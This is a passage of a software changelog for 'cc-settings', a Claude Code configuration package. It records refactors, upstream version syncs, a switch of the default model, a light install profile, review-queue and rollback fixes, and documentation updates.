- **Scripts cluster** — new `src/lib/artifact-store.ts` (timestamp IDs, `latest` symlink dance, list/resolve) shared by `checkpoint` and `handoff`, which had reimplemented it twice (on-disk formats and CLI surfaces unchanged); new `src/lib/tsc.ts` `runTsc()` shared by `post-edit-tsc`/`pre-commit-tsc`; `frontmatter-validate.ts`'s three identical walkers became one generic walker + spec table; `claude-audit` got a real entry point (`bun run claude-audit`) after its `/audit` skill was retired; `new-note` uses the canonical `runGit`.
- **Test files renamed for their subject, not the migration that created them** — `phase2-scripts.test.ts` → `scripts-smoke.test.ts`; `phase3-libs.test.ts` dissolved into `mcp.test.ts` (ending split MCP coverage) and `lib-helpers.test.ts`. `buildPermissionsBlock` moved from the `gen-permissions-doc` script into `src/lib/permissions-doc.ts` (the one script that moonlighted as a lib).
- **Rules dedup** — `rules/react-perf.md` no longer repeats three blocks verbatim from `performance.md` (both load together on every React file); it now cross-links and keeps only additive content. `profiles/webgl.md`'s instancing example rewritten without `useMemo` per its own React Compiler guidance.

### Fixed

- **Stale-hook false positives in `audit:hooks`** — upgraders who carried renamed/removed hook scripts (`parallelmax-nudge.ts`, `review-queue-nudge.ts`, `track-tldr.ts`, `tldr-stats.ts`) saw them classified `suspicious` and `bun run audit:hooks` exited 1. Two-part fix: (1) the settings merger now prunes all four as deprecated patterns (same mechanism as `parallelmax-judge.ts`); (2) the auditor gains a `stale` severity (exit 0) for shipped-pattern commands whose script file no longer exists on disk — distinct from `suspicious` (dropped payload, file exists but is unmanifested). The `formatAuditReport` summary now reads `N stale` and includes a dedicated `⚠ STALE` section with a remediation line. `hasSuspicious` is unaffected by stale findings.
- **Backup failure now aborts the install** (was: `tar` exit code ignored, install proceeded into `cleanOldConfig`'s `rm -rf` with no restore point — the advertised `--rollback` safety net silently didn't exist on backup failure).
- **A typo in `config/*.json` now fails the install loudly** — `composeSettings` schema-validates the composed fragments and throws; previously team-config validation was debug-log-only. User-settings forward-compat tolerance is unchanged.
- `readJsonOrNull` no longer mislabels `EACCES`/`EISDIR` as "not valid JSON" — only real parse failures wrap as `JsonParseError`.
- `src/lib/status.ts` parses `settings.json` once with the `Settings` schema instead of four bare casts; `checkpoint restore` validates the (user-editable) checkpoint file instead of crashing on malformed input.
- `~/.claude/session-titles/` is now pruned by session-start (>30 days); it previously grew unboundedly.
- `stop-summary` wording now says what it measures (working-tree modified files, not "session touched").
- `MANUAL.md` no longer references the nonexistent `web-vitals` rule; `@inquirer/confirm` bumped 6.1.0 → 6.1.1.

## [11.23.1] — 2026-06-10

Manifest-only sync with Claude Code **v2.1.170**. No schema, config, hook, or doc changes.

**Adopted:** nothing — v2.1.170's headline (Claude Fable 5 GA) was already adopted in cc-settings 11.23.0 (default model, agent schema alias, docs).

**Skipped:**
- Fable 5 announcement bullets — already adopted (see 11.23.0).
- Fix for sessions launched from the VS Code integrated terminal not saving transcripts / appearing in `--resume` — upstream bug fix, no cc-settings surface.

**Files changed:**
- `upstream/claude-code-manifest.json` (claudeCodeVersion 2.1.169 → 2.1.170, lastScan 2026-06-10)
- `src/setup.ts` (VERSION 11.23.0 → 11.23.1)
- `CHANGELOG.md`

## [11.23.0] — 2026-06-09

Adopts **Claude Fable 5** (`claude-fable-5`) — Anthropic's new top tier above Opus, tuned for agentic/software-engineering work — as the cc-settings default model.

### Added

- `fable` recognized as a first-class model alias in the agent/profile schema (`src/schemas/agent.ts`, regenerated `schemas/agent.schema.json`) and documented in the settings, profiles, and frontmatter alias tables. Fable 5 is 1M-context natively, so no `[1m]` pin is needed (unlike `opus[1m]`/`sonnet[1m]`).

### Changed

- **Default session model `opus[1m]` → `fable`** (`config/10-core.json`).
- **Deep-reasoning agents → `fable`**: `maestro`, `planner`, `reviewer`, `security-reviewer`, `implementer` (were `opus`). Mechanical agents (`tester`, `scaffolder`) stay `sonnet`; `explore`/`deslopper` stay `inherit` (now riding a Fable session).
- **Temporary rollout boost**: `CLAUDE_CODE_SUBAGENT_MODEL` `sonnet` → `fable` **through 2026-06-21**. On 2026-06-21, revert this single value back to `sonnet` (the "session + heavy agents" steady state) — session + heavy agents stay on Fable, teammate fan-out drops back to Sonnet. This is the only delta between the boost and the steady state.

> ⚠️ **Cost**: Fable 5 is ~2× Opus token cost ($10/$50 per Mtok). The default + agent-routing changes raise team-wide spend accordingly.
> 🌐 **Providers**: Fable 5 is first-party API / claude.ai Max. On AWS / Bedrock / Vertex / Foundry, fall back to `opus` (pin `claude-opus-4-8`) until Fable is offered there.

## [11.22.0] — 2026-06-09

Adds a `--light` install profile: a **permanent, beginner-friendly tier** for teammates who don't want the full cc-settings surface. Light is raw Claude Code with exactly two cc-settings additions — the statusLine and the `share-learning` skill — and nothing else.

### Added

- **`--light` install flag (`bash setup.sh --light`).** Installs raw Claude Code plus only the statusLine and the `share-learning` skill. Drops everything else cc-settings normally ships: no CLAUDE.md, no AGENTS.md, no agents, rules, profiles, contexts, or docs; no MCP servers (including context7); no hooks beyond the statusLine command; no effort override (Claude Code default); no permission rules (Claude Code defaults). The two tiers are both permanently supported — re-run `setup.sh` without `--light` to upgrade to full, or with `--light` to downgrade.
- **`src/lib/light-profile.ts`** — single manifest expressing light as a declarative subtractive diff over the full source (`LIGHT_SKILLS`), plus two pure transforms: `applyLightProfile` (reduces composed settings to `$schema` + `statusLine`) and `stripManagedSettings` (removes the full cc-settings footprint from an existing `settings.json` on a full→light switch, while preserving genuinely user-authored env vars, MCP servers, permission rules, and hook groups).
- **Profile recorded in the install sentinel** (`.cc-settings-version` `profile` field) and surfaced in `--status`; light installs no longer report the ~27 full-tier skills as "missing."
- Parity-guard + transform unit tests (`tests/light-profile.test.ts`) and install-e2e coverage for fresh light, full→light (footprint fully stripped to `$schema` + `statusLine`), and light→full (everything restored).

### Changed

- **Idempotent tier switching.** `installConfigFiles`/`installSettings` are profile-aware; a full→light switch strips cc-settings-managed MCP servers (from both `settings.json` and `~/.claude.json`), hooks, env overrides, permission rules, scalar settings, and removes CLAUDE.md/AGENTS.md/agents/rules/profiles/contexts/docs. `installDependencies` skips the `llm-tldr`/jq/pipx setup for light (it runs no hooks needing them).
- Docs: README "Install" + "Common commands", project `CLAUDE.md` Development section, and a new MANUAL "Light vs Full" section all document `--light`.

## [11.21.0] — 2026-06-09

Upstream sync to Claude Code 2.1.169. One surface-area release — 2.1.169 adds a new settings key and a handful of env vars alongside a large batch of bug fixes. Manifest bumped `2.1.168` → `2.1.169`; version bumped minor for the new settings key + env vars.

### Added

- **`disableBundledSkills` settings key (2.1.169).** Hides Anthropic's *bundled* skills, workflows, and built-in slash commands from the model — the upstream-shipped set only; cc-settings' own skills/agents/rules are unaffected. Useful when the bundled surface competes with project skills for the selector's attention (relevant to the 40-skill soft cap). Boolean, global scope. Added to `src/schemas/settings.ts` (global-toggles block, next to `disableSkillShellExecution`), `upstream/claude-code-manifest.json` `knownSettingsKeys`, and `docs/settings-reference.md` (table + a detailed `###` section mirroring `disableSkillShellExecution`). The schema is `passthrough`, so live configs carrying the key already parsed — enumerating keeps the manifest honest and documents the surface.
- **Three env vars (2.1.169)** added to `upstream/claude-code-manifest.json` `knownEnvVars` and the `docs/settings-reference.md` env table:
  - `CLAUDE_CODE_DISABLE_BUNDLED_SKILLS` — per-session counterpart of the `disableBundledSkills` setting.
  - `CLAUDE_CODE_SAFE_MODE` — counterpart of the new `--safe-mode` flag; boots with all customizations (CLAUDE.md, plugins, skills, hooks, MCP) disabled for troubleshooting.
  - `API_FORCE_IDLE_TIMEOUT` — `=0` opts out of the restored default 5-minute Vertex/Foundry idle-stream timeout (a stalled stream now aborts instead of hanging).

### Changed

- **Upstream sync to Claude Code 2.1.169.** Triaged the full 2.1.169 changelog. Beyond the key + env vars above, nothing touches a surface cc-settings ships. Notable skips, with reasons: the new **`/cd` command** and **`--safe-mode` flag** are native (the env-var counterpart is captured); the **"CLAUDE.md is too long" threshold now scales with the model's context window** is a native warning orthogonal to our line-based `CC_CLAUDE_MD_*` monitor (different mechanism — not a dedupe); the **managed `allowedMcpServers`/`deniedMcpServers` reconnect-enforcement fix** needs nothing (our schema already accepts these keys); and the remaining ~25 bullets are bug fixes and runtime/UI tweaks (Up/Down history-row navigation, macOS claude.ai startup stall, Windows `claude -p` hang, Remote Control reconnect, `claude agents --json` fields, background-session flag preservation, OTEL cert-path trust gating, CPU/streaming perf, skill-tag contrast) with no config surface.

### Files changed

- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `schemas/settings.schema.json` (regenerated via `bun run schemas:emit`)
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `src/setup.ts`
- `CHANGELOG.md`

## [11.20.0] — 2026-06-08

Upstream sync to Claude Code 2.1.168. Two of the three releases (2.1.167, 2.1.168) are bug-fixes-only; the one surface-area change is the `fallbackModel` settings key in 2.1.166. Manifest bumped `2.1.165` → `2.1.168`; version bumped minor for the new settings key.

### Added

- **`fallbackModel` settings key (2.1.166).** Configures up to three fallback models tried in order when the primary model is overloaded or unavailable; the same release made the `--fallback-model` CLI flag apply to interactive sessions too, so the setting is its persistent counterpart. Not yet in upstream docs, so the shape is inferred from the changelog ("up to three… tried in order") and modeled as `string | string[]` — a permissive superset mirroring `forceLoginOrgUUID` (the flag takes one model, the setting allows three). Added to `src/schemas/settings.ts` (GENERAL block), `upstream/claude-code-manifest.json` `knownSettingsKeys`, and the `docs/settings-reference.md` table. The schema is `passthrough`, so live configs carrying the key already parsed — enumerating keeps the manifest honest and documents the surface.

### Changed

- **Upstream sync to Claude Code 2.1.168.** Triaged all of 2.1.166 (2.1.167/2.1.168 are "Bug fixes and reliability improvements" with no detail). Beyond `fallbackModel`, nothing else touches a surface cc-settings ships. Notable skips, with reasons: the **deny-rule glob** change (`"*"` denies all tools; allow rules reject non-MCP globs; unknown deny tool-names warn at startup) needs no work — `src/schemas/permissions.ts` deliberately validates only rule *keys*, not rule strings, and our allow/deny rules are all concrete `Tool(pattern)` form with no bare tool-name globs or unknown tools; cross-session `SendMessage` authority hardening is native security behavior; `MAX_THINKING_TOKENS=0` / `--thinking disabled` / per-model thinking toggle is behavioral on a pre-existing env var we don't set; the fallback-model retry on non-retryable errors is native runtime behavior; the managed `allowedMcpServers`/`deniedMcpServers` `${VAR}` predicate fix needs nothing (our schema already accepts arbitrary string values); and ~17 CLI/TUI/bug fixes have no config surface.

### Files changed

- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `schemas/settings.schema.json` (regenerated via `bun run schemas:emit`)
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `src/setup.ts`
- `CHANGELOG.md`

## [11.19.0] — 2026-06-05

Upstream sync to Claude Code 2.1.165. Two of the three releases (2.1.164, 2.1.165) are bug-fixes-only; the one surface-area change is in 2.1.163. Manifest bumped `2.1.162` → `2.1.165`; version bumped minor for the new settings keys.

### Added

- **`requiredMinimumVersion` + `requiredMaximumVersion` managed settings (2.1.163).** Claude Code refuses to start if its version falls outside the allowed range. New keys, distinct from the older `minimumVersion` (which they pair with conceptually but do not replace). Both `string`, enterprise/managed scope. Added to `src/schemas/settings.ts` (ENTERPRISE/MANAGED block), `upstream/claude-code-manifest.json` `knownSettingsKeys`, and the `docs/settings-reference.md` table. The schema is `passthrough`, so live configs carrying these keys already parsed — enumerating keeps the manifest honest and documents the surface.

### Changed

- **Upstream sync to Claude Code 2.1.165.** Triaged all of 2.1.163 (2.1.164/2.1.165 are "Bug fixes and reliability improvements" with no detail). Beyond the two settings keys above, only one bullet touches a surface cc-settings ships: `Stop` and `SubagentStop` hooks may now return `hookSpecificOutput.additionalContext` to feed Claude context and keep the turn going without being labeled a hook error. This is a runtime-output capability, not a config field, so there's no zod change — documented as a one-line note in `docs/hooks-reference.md` (cc-settings already ships `stop-summary.ts` + SubagentStop logging). Everything else skipped: `/plugin list` and `/btw` "c to copy" (native UI/commands), the Skills `\$` literal-`$`-before-digit escape (no skill emits `$N`), stdio MCP receiving `CLAUDE_CODE_SESSION_ID` on `--resume` (env var already tracked), and ~17 bug fixes. One bug fix is a quiet win with no action on our side: `if: "Bash(...)"` hook conditions were firing on every command containing `$()`/`$VAR` (and `$HOME` deny-rule paths weren't blocking) — 2.1.163 fixes both upstream, making our existing `if:`-conditioned hooks and home-dir deny rules more correct for free.

### Files changed

- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `schemas/settings.schema.json` (regenerated via `bun run schemas:emit`)
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `docs/hooks-reference.md`
- `src/setup.ts`
- `CHANGELOG.md`

## [11.18.0] — 2026-06-04

Fixes the review-queue statusline nag (`⚠ N review`) staying red forever in PR / fast-forward-merge workflows. The `awaiting` counter incremented per writeable agent spawn but **only drained on a local `git commit` that Claude itself ran** (`isGitCommit` + `commitSucceeded` in `src/hooks/review-queue-nudge.ts`). Work that landed any other way — pushing a branch for a PR, a fast-forward `git pull`, a pulled-down PR merge, or a commit made in another terminal — never reset it, so it accumulated permanent false "review debt". The drain now recognizes how work actually advances.

### Changed

- **Review-queue drains on more than a local commit.** Three new drain/reconcile paths, on top of the existing commit drain:
  - **Successful `git push`** (`isGitPush` + `pushSucceeded`) — pushing a batch off for review/CI is a clean "done with this" boundary. `pushSucceeded` requires a positive ref-update signal (`->`, `[new branch]`/`[new tag]`, or "Everything up-to-date") and no failure marker (`rejected`/`fatal:`/`error:`/`failed to push`), so a rejected push does **not** drain.
  - **HEAD advanced** — a new `lastHead` SHA on `ReviewQueueState` is the baseline; when a HEAD-moving Bash command (`pull`/`merge`/`rebase`/`reset`/`checkout`/`switch`/`cherry-pick`/`am`/`revert`, via `movesHead`) leaves HEAD past the baseline, the queue drains (`onHeadObserved`). This catches fast-forward pulls and pulled-down PR merges. The first observation only records a baseline — never a spurious drain.
  - **SessionStart reconcile** — folded into the existing `src/scripts/session-start.ts` (no new hook registration). On a non-empty queue it re-reads HEAD and drains if it advanced since last session, catching commits made in another terminal between sessions. Fail-soft: any git error leaves the queue untouched.
  - HEAD reads use the existing `runGit` helper (`src/lib/git.ts`, already trims + fails soft) and only fire on git-ish Bash commands, never on the statusline hot path. The cognitive-surrender check and read-only-agent exemption are unchanged.
  - **Files changed:** `src/lib/review-queue.ts` (state field + `onCommit(head?)`, `isGitPush`, `pushSucceeded`, `movesHead`, `onHeadObserved`), `src/hooks/review-queue-nudge.ts` (push + HEAD-reconcile branches, `currentHead`), `src/scripts/session-start.ts` (reconcile block), `tests/review-queue.test.ts` (+7 unit/e2e tests, 24 in-file).

## [11.17.1] — 2026-06-04

Upstream sync to Claude Code 2.1.162 — a bug-fix / UI-polish release with **no cc-settings surface**. Manifest bumped `2.1.161` → `2.1.162`; version bumped patch.

### Changed

- **Upstream sync to Claude Code 2.1.162.** Triaged all 28 changelog bullets: every one is a bug fix (read-only config-dir startup hang, WebFetch preapproved-domain permission rules, Windows backslash/case-variant permission matching, Esc-at-turn-start drop in stream-json/SDK, emoji-in-MCP-description API 400s, MCP per-server `timeout` <1000 ms watchdog floor, LSP `workspaceSymbol`, ~10 `claude agents` rendering/attach/paste fixes, `SendMessage` deep-dir, stale-model background sessions, Write-result crash, `EADDRINUSE`), a UI/startup-polish tweak (`/effort` persist confirmation, slash-command-click-to-fill, Remote Control footer pill, quieter startup, removed Chrome/marketplace startup messages), or CLI-output/internal plumbing (`claude agents --json waitingFor`, spawn-failure error-class reporting). None add a settings key, hook event/type, env var, agent frontmatter field, MCP field, builtin tool, or permission mode. `Grep`/`Glob` (the `--tools` change) and the MCP `timeout` field already exist in our manifest/schema unchanged. The Windsurf → "Devin Desktop" rename applies to Claude Code's `/ide` menu labeling, not the external editor or the still-valid `.windsurfrules` interop that `src/scripts/project-init.ts` generates — deliberately left as-is.

## [11.17.0] — 2026-06-03

Versions the work merged in #38–#42, which had accumulated in `[Unreleased]` without a version bump: the team-knowledge repo migration, a nuclear-review maintainability pass, retirement of the automated upstream-sync cron + sync to Claude Code 2.1.161, dynamic-workflow guidance fold-ins paid for by removing a dead-telemetry loop (net −107), and a docs-accuracy pass that purged retired skill names and deleted the redundant `USAGE.md`.

### Changed

- **Docs accuracy pass (post-session).** Skill counts updated to 34 across `CLAUDE-FULL.md`, `CLAUDE.md`, and `MANUAL.md`. Dead skill names (`ask`, `premortem`, `compare-approaches`, `discovery`, `prd`, `create-handoff`, `resume-handoff`, `long-task`, `lenis`, `audit`, `versions`) removed from `MANUAL.md`, `skills/README.md`, `docs/frontmatter-reference.md`. Added missing skills (`freeze`, `plan-ceo-review`, `retro`, `strategist`) to the MANUAL.md All Skills table. Removed deleted TLDR telemetry hook rows from `MANUAL.md` and `docs/hooks-reference.md` (`track-tldr`, `mcp__tldr`). Regenerated fork/main/inherit skill lists and agent-delegation table in `docs/frontmatter-reference.md` to match ground truth. Fixed retired-skill references (`/compare-approaches`, `/long-task`) in `agents/maestro.md` and `docs/github-workflow.md`. **Removed `USAGE.md`** — an uninstalled, unlinked onboarding doc that duplicated `MANUAL.md` and had drifted badly (its skill tables had been swept for dead names repeatedly; the recurring drift was the signal it was redundant). Also removed two empty local dirs (`.claude/worktrees`, `.claude/agent-memory/oracle`).
- **Retired the automated upstream-sync cron in favor of manual `/cc sync`.** The daily GitHub Action (`.github/workflows/upstream-sync.yml`) and the `--open-pr` path in `src/upstream/scan.ts` only ever bumped a version number and dumped the drift string into a PR body. The scanner's `diffSets` compares the manifest against cc-settings' *own* zod schema — never upstream — and it never fetched the changelog, so it was structurally blind to new features, settings keys, env vars, hook events, and dedupe opportunities. That triage is the human-reviewed skill's job; the bot's PRs looked actionable but weren't, and raced the manual flow. Removing it also avoids a standing CI credential (making the cron *smarter* would have meant baking an `ANTHROPIC_API_KEY`/OAuth token into repo secrets and burning it unattended on every release).
  - **Removed** — `.github/workflows/upstream-sync.yml`; `openSyncPr`/`saveManifest` and the `--open-pr` branch in `src/upstream/scan.ts` (now a pure dry-run detector, no `writeFile`/`runProcessFull` imports); stale "daily GH Action"/"bot owns this file" references in the manifest `description`/`source`, `skills/cc/SKILL.md`, `src/schemas/skill.ts`, and the `.github/workflows/ci.yml` `upstream-scan` comment.
  - **Kept** — `bun run upstream:scan` (the dry-run detector) and its non-gating CI job, now the manual way to spot drift before running `/cc sync`.
- **Upstream sync to Claude Code 2.1.161.** Manifest bumped `2.1.160` → `2.1.161`. The release is otherwise all bug fixes / UI / perf with no cc-settings surface; the one tracked addition is `CLAUDE_CODE_TMPDIR` (surfaced by the `EADDRINUSE`/Unix-socket fix), added to the manifest `knownEnvVars` and the `docs/settings-reference.md` env-var table. `OTEL_RESOURCE_ATTRIBUTES` now feeds metric-datapoint labels but is a generic OTEL SDK var outside our CC-specific tracking convention — deliberately skipped.
- **Removed the dead TLDR session-stats telemetry pair** (`src/scripts/track-tldr.ts` + `tldr-stats.ts`, their hook registrations, tests, and doc rows). It was a closed read-loop — track-tldr accumulated an *estimated* token-savings counter that only tldr-stats read, to print a vanity box at session end. No external consumer; TLDR itself is unaffected. Verified `swarm-log.ts` (feeds `/review-batch`) and `session-title.ts` (powers `claude --resume <name>`) are load-bearing and kept.
- **Folded Anthropic's dynamic-workflows learnings into existing guidance — no new files, no new skills.** Distilled the "A harness for every task" write-up into the places that already decide *when to orchestrate*, rather than adding surface:
  - `skills/orchestrate/SKILL.md` — the dynamic-workflows section now leads with the **trigger** (the three single-window failure modes: agentic laziness, self-preferential bias, goal drift) instead of task type, names the canonical shapes (classify-and-act, fan-out-and-synthesize, generate-and-filter, tournament, loop-until-done), and surfaces quick workflows, token budgets, and the quarantine pattern for untrusted-input triage.
  - `CLAUDE-FULL.md` — failure-mode trigger added to the delegation decision tree.
  - `skills/oracle/SKILL.md` — compare mode now prefers pairwise/tournament judgment over absolute weighted scores for close or taste-heavy calls (comparative judgment resists the score-compression that clusters everything at 6–8).
  - `MANUAL.md` — token-budget directive for workflows; `skills/nuclear-review/SKILL.md` — its example workflow reframed as a template to adapt, not run verbatim.
  - **Deliberately not done**: the proposed `/ship` → `bun run proof` consolidation was rejected — `bun run proof` is a cc-settings-repo-local script, and `/ship` runs in *any* project, so the cut would have broken it everywhere else. Caught by verifying the (adversarially-generated) cut list instead of trusting it.
- **Shared team-knowledge migrated from GitHub Project #7 to a markdown repo** (`darkroomengineering/team-knowledge`). The board was structurally hostile to its primary consumers (agents): network-gated GraphQL reads, not greppable offline, and no linter-enforced structure — `gh project item-create` never set the `Kind` field, so every `/share-learning` post landed `kind: None` and was invisible to a Kind-filtered query. The repo is one note per file + a generated `INDEX.md`, mirroring the local auto-memory tier. Decision + roadmap: `docs/plans/knowledge-repo-migration.md` (weighted comparison scored repo 795 vs board 515).
  - **New** — `src/schemas/knowledge.ts` (zod frontmatter contract: `name`/`kind`/`tags`/`added-by`/`supersedes`), `src/lib/lint-knowledge.ts` + `src/scripts/lint-knowledge.ts` (`bun run lint:knowledge`), `src/scripts/new-note.ts` (`bun run new-note`), `tests/lint-knowledge.test.ts`, emitted `schemas/knowledge.schema.json`.
  - **Changed** — `/share-learning` now reads `INDEX.md` for dedup and writes notes via `gh api` (was `gh project item-list`/`item-create`); `docs/knowledge-system.md`, the `AGENTS.md` Knowledge Routing section, and assorted docs retargeted; env `KNOWLEDGE_PROJECT_NUMBER` → `KNOWLEDGE_REPO`.
  - **Companion** — darky's `search_team_knowledge` reader rewritten for the repo substrate (darkroom-os#18); env `DARKY_KNOWLEDGE_PROJECT_NUMBER` → `DARKY_KNOWLEDGE_REPO`.
- **Nuclear-review maintainability pass** — whole-codebase audit findings landed as behavior-preserving cleanups (467 tests green, no behavior change):
  - **`src/lib/io.ts` deleted** — its lone `readStdin` helper duplicated `hook-runtime.ts`'s `readHookInput` (stdin drain + `JSON.parse` with fallback). The three callers — `src/hooks/statusline.ts`, `src/scripts/stop-failure.ts`, `src/scripts/log-bash.ts` — now use the canonical helper; barrel export dropped from `src/lib/index.ts`.
  - **Version sentinel reader consolidated** — `~/.claude/.cc-settings-version` was read by two functions with their own parse+guard. `src/lib/version-delta.ts` now owns the single reader (`readSentinelInfo` + `SentinelInfo` type); `readInstalledVersion` delegates to it; `src/lib/version-drift.ts` drops its copy; `src/scripts/session-start.ts` and `tests/version-drift.test.ts` import from delta.
  - **`src/lib/status.ts`** — removed the back-compat `MANAGED_SKILLS` re-export (no external consumers; callers already import from `managed-skills.ts`).
  - **`src/lib/settings-merge.ts`** — replaced the `as UnknownRecord` + eight `as StringArray` casts in `permissionsStrategy` with runtime-guarded `asRecord` / `stringArrayField` helpers, so a corrupt `settings.json` degrades to empty rules instead of handing a bad shape to the union.
  - **`src/upstream/scan.ts`** validates the npm `latest` response with a zod `safeParse` instead of a raw cast; **`src/scripts/post-failure.ts`** drops a redundant second `.slice(0, 200)` that was eating the truncation ellipsis; **`src/scripts/pre-commit-tsc.ts`** drops an unnecessary `Promise.all` tuple cast.

### Fixed

- **Stale dynamic-workflow trigger keyword** — `skills/orchestrate/SKILL.md` said the one-shot trigger was the word `workflow`; the force-keyword was renamed `workflow` → `ultracode` in CC v2.1.160. Corrected to `ultracode` (natural-language "use a workflow" still works as opt-in).
- **`skills/ship/SKILL.md` had two `Step 8` headers** — the post-push CI-watch step is now `Step 9`.
- **`--rollback` now restores `~/.claude.json`** — `createBackup`/`cmdRollback` in `src/setup.ts` archived only `settings.json`/`CLAUDE.md`/`AGENTS.md` under `~/.claude`, so the MCP config `installMcpToClaudeJson` rewrites (at `~/.claude.json`, *outside* `~/.claude`) had no rollback path. Backups are now `$HOME`-relative and include it; `cmdRollback` sniffs the archive layout so older `~/.claude`-relative backups still restore to the right place.
- **`src/scripts/session-title.ts`** read the prompt from `process.env.PROMPT` only, silently no-op'ing whenever Claude Code delivered `UserPromptSubmit` data via stdin JSON (the primary path). It now reads via `readHookInput<{ session_id, prompt }>` with env fallback, matching the sibling `delegation-detector.ts` hook on the same event.

## [11.16.0] — 2026-06-02

Two additions: a **deslop advisory probe** in the proof-of-work gate (the framework-agnostic sibling to react-doctor), and a shift to **PR-by-default** as the standard workflow (with a repo PR template that dogfoods the plain-English standard).

### Added

- **deslop advisory probe** — `src/lib/proof-of-work.ts` gains `detectDeslop()`, `runDeslop()`, and the pure, unit-tested `sumDeslopFindings()`; `bun run proof` appends a deslop pass when the project depends on `deslop-cli`. Same shape as the react-doctor probe: **advisory** (never flips the verdict or exit code), and **opt-in by dependency** so local `npx` resolves the pinned binary with no network fetch. deslop (millionco, MIT) is a framework-agnostic cross-file dead-code / unused-export / circular-import scanner — the deterministic floor under the `deslopper` agent, catching what Biome's per-file linting can't. Reports total findings across categories (`X findings`). Silent for projects without it.
- **`config/30-permissions.json`** — narrow `Bash(npx deslop:*)` allow rule (not a blanket `npx`). `docs/settings-reference.md` permissions block regenerated.
- **`rules/typescript.md`** — Tools bullet documenting the pinned deslop invocation as an advisory pre-filter.
- **`.github/PULL_REQUEST_TEMPLATE.md`** — a repo PR template embodying the v11.15.0 plain-English standard ("What this does" → Summary → Test Plan).

### Changed

- **PR-by-default workflow** — `rules/git.md` adds an "Open a PR by default" note: feature-branch + PR is the norm (most Darkroom client projects protect `main`), and direct `git push origin main` is the reserved exception for repos that explicitly allow it. Corrects the prior assumption that direct-to-main was a standing default.
- **`skills/proof-of-work/SKILL.md`** — the advisory-probe paragraph now covers both react-doctor and deslop (was react-doctor only).

## [11.15.2] — 2026-06-02

Fix a pre-existing **Windows** bug in the `/freeze` edit-scope lock. It was latent on `main` since `/freeze` shipped (`ee74a4e`) because changes had been direct-pushed without watching the Windows CI jobs — and it surfaced the moment a PR's CI matrix was actually watched to completion (a payoff of moving to PR-by-default).

### Fixed

- **`src/lib/freeze.ts`** — `isWithinBoundary` hard-coded a forward-slash separator (`absFile.startsWith(\`${absRoot}/\`)`). `node:path`'s `resolve` emits `\` paths on Windows, so the subtree match never fired there — freeze would have rejected *every* in-boundary edit at runtime, and the tests failed. Now uses the platform separator (`sep`). Behaviour is identical on macOS/Linux (`sep === "/"`).
- **`tests/freeze.test.ts`** — the two `toAbsolute` assertions hard-coded POSIX output strings (`"/repo/src/a.ts"`), which can't hold on Windows (`resolve` yields `C:\…\`). They now derive expectations through `resolve`, so they're platform-agnostic. The `isWithinBoundary` boolean tests needed no change — they assert containment, which the `sep` fix makes correct on every OS.

## [11.15.1] — 2026-06-02

Close two doc/wiring drifts left by this session's feature releases — surfaced by an audit of "what does each change touch vs what should it touch".

### Fixed

- **`skills/proof-of-work/SKILL.md`** was out of sync with the gate it documents: it described `bun run proof` as detecting only typecheck/test/lint, with no mention of the **react-doctor advisory probe** added to the gate in v11.13.0. Added a paragraph documenting it (advisory, pinned binary, telemetry off, never flips the verdict, silent when absent).
- **`agents/reviewer.md`** never received the plain-English standard from v11.15.0 — that landed only in the `review` *skill*. Since the reviewer agent runs both via that skill (`agent: reviewer`) AND via direct `Agent(reviewer, …)` delegation, direct invocations bypassed the standard. Its Review Summary now leads with plain-English ("what this change does"), and feedback step 6 now requires plain-English comments ("like you're talking to a teammate, not citing a rulebook").

## [11.15.0] — 2026-06-02

Make PR descriptions and review comments lead with a **plain-English summary of what the change does** — fixing the recurring failure mode where our PRs read as technical and over-engineered (the diff restated in jargon). Inspired by the "explain the why, plainly" spirit of a teaching-prompt gist, minus its quiz/tutor machinery, with an explicit "signal, not spam" bar so the summary is useful, not filler.

### Changed

- **`rules/git.md`** — the canonical PR template now leads with a `## What this does` section (2–3 plain sentences naming the real-world effect, not the mechanism) above the technical `## Summary` and `## Test Plan`. Added a **"Signal, not spam"** rubric: every sentence earns its place, explain the *why* not just the *what*, don't make a small change sound big, no jargon dump / diff-restating / AI filler, and — if you can't say it plainly, that's a sign the change is unclear, not a cue for bigger words.
- **`skills/ship/SKILL.md`** — Step 7 no longer uses `gh pr create --fill` (which dumps commit messages into the body and is the root cause of the technical-sounding PRs). It now authors the body via `--body` with a heredoc that leads with "What this does", and instructs writing that summary from the diff's *purpose*, not by pasting commit subjects.
- **`skills/review/SKILL.md`** — the review Summary line now models the standard (plain-English "what this change does" first), and a new "Remember" bullet asks for comments written like you're talking to a teammate, not citing a rulebook.

### Notes

- No new skill — this is a writing standard threaded through the existing PR/review surfaces (still 31 skills).
- Deliberately dropped the gist's interactive elements (quizzes, ELI5/14 levels, comprehension checkpoints): the goal is a useful description on the PR, not a tutoring session.

## [11.14.0] — 2026-06-02

Fold **Tailwind v4 token consolidation** into the existing `design-tokens` skill — the inverse of its generation modes (audit-and-reduce an over-grown token set to fewer tokens with identical render). Method ported and **adapted** from [millionco/skills](https://github.com/millionco/skills) (MIT), not installed via their `npx skills add` (same curation reasons as the react-doctor installer). `bun run lint:skills` clean; still **31 skills** (folded, not added — honours the 40-skill soft cap).

### Added

- **`skills/design-tokens/SKILL.md`** — new "Consolidation" section: the required audit-first order (parse blocks → compute the LIVE set transitively → count globals.css's own utility-class `var()` deps → rename-map-as-data codegen → verify), the two reduction levers (dead deletion, value-similar collapse), the "don't inline into arbitrary values" rule, and the five collapse-safety checks most likely to bite (scoped overrides, same-side L=0.5 rule, transparent-in-one-mode, canonical-source precedence, `bg-X`/`--background-image-X` name collisions). Frontmatter `description` extended with consolidation triggers ("reduce tokens", "dedupe tokens", "too many tokens", "consolidate tokens").
- **`MANUAL.md`** — `/design-tokens` blurb + skills-table row updated to cover consolidation.

### Notes on the port (deliberate constraints)

- **Adapted, not copied.** The source assumes `pnpm typecheck/lint/format/build` and a `pnpm --filter web` monorepo; the ported verify loop is Darkroom-native (`bun run typecheck` / `tsgo --noEmit` · `biome check --write` · `bun run build`), with a one-line note for pnpm-monorepo paths. Distilled to ~45 lines (from ~150) — the essential method + highest-value gotchas, authored in our voice.
